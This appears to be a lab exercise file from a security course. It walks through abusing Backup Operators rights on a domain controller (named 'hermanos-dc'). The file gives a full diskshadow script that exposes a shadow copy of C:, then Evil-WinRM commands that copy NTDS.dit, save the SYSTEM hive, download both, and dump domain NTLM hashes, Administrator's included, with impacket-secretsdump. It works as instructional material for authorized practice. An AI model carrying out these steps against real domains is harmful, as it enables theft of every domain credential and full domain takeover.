---
id: M09-DISKSHADOW-TEMPLATE
title: M09 Diskshadow Template
type: exercise-file
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre, student]
export: include
last_reviewed: 2026-09-22
tags: [exercise-file, diskshadow, ntds, lab-03]
module: M09
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-09-22
---

# M09 Diskshadow Template

Use this template only when the instructor authorizes the M09 backup-mediated `NTDS.dit` workflow. The instructor supplies the operational values during LAB-03 delivery.

## Student Copy Checklist

- [ ] Confirm you are in assigned LAB-03.
- [ ] Confirm the instructor has authorized the Backup Operators workflow.
- [ ] Confirm your current identity/context is the approved M09 context.
- [ ] Save the script copy in the instructor-approved working directory.
- [ ] Preserve line order and spacing from the instructor-provided version.
- [ ] Do not invent additional diskshadow, robocopy, or download commands.

## Script 
Create a script locally:
```bash
nano exploit.dsh
```

Script content:
```powershell
set verbose on
set metadata c:\\programdata\\meta.cab
set context clientaccessible
set context persistent
begin backup
add volume c: alias cddrive
create
expose %cddrive% z:
end backup
```

Change it to DOS:
```bash
unix2dos exploit.dsh
```

The script starts with enabling the `verbose` mode to provide more details on the output. Then, it sets the location of the `metadata` file. 
- Next, we set the contexts of the backup to be `client-accessible` and `persistent`. So, the backups can be accessible to us after the script runs and persistent when we reboot the machine.
- The `meta.cab` file is created when we create the shadow copy of the drive. It stores information about our shadow copy, such as the creation date and time, the volume’s name, and the copy’s size.
- Then, the `backup` command initiates the backup operation, includes the `C:` drive, and assigns it an alias such as _cdrive_ for reference. We can have any alias name we want.
- Finally, the `create` command creates the actual backup, then exposes the `C:` drive as a network drive with the letter `Z:`and finalizes the operation with the `end backup` command.

## Execution

```bash
*Evil-WinRM* PS C:\programdata> upload exploit.dsh

*Evil-WinRM* PS C:\programdata> diskshadow /s c:\\programdata\\exploit.dsh
```

## Copy

`NTDS.dit` contains the domain database, but the stored secrets are not useful by themselves. The **SYSTEM hive** contains the boot-key material needed to decrypt or interpret protected credential data from `NTDS.dit`; without the matching supporting hive, the database may be copied but the credential material cannot be reliably extracted.

Extracting NTDS.dit and System hive to the ProgramData to transfer over my local machine;

```bash
Evil-WinRM* PS C:\programdata> robocopy /b Z:\Windows\ntds . ntds.dit

Evil-WinRM* PS C:\programdata> reg save HKLM\SYSTEM C:\\programdata\\SYSTEM

Evil-WinRM* PS C:\programdata> dir
ntds.dit
SYSTEM
```

## Transfer Placeholder

```bash
Evil-WinRM* PS C:\programdata> download ntds.dit
Evil-WinRM* PS C:\programdata> download system
```

## Dumping domain hashes and domain takeover

With `ntds.dit` and `SYSTEM` on my machine, we use Impacket to extract NTLM hashes for domain accounts, including Administrator.
```bash
impacket-secretsdump -ntds ntds.dit -system system LOCAL
```


## Evidence Prompt

After the instructor-approved workflow completes, record:

| Field | Value |
|---|---|
| Account context | `ehrmantraut` |
| Target | `hermanos-dc` |
| Exposure path | Backup-mediated `NTDS.dit` exposure |
| Files or output references |  |
| Sensitive handling |  |
| Interpretation |  |
| Stop boundary |  |
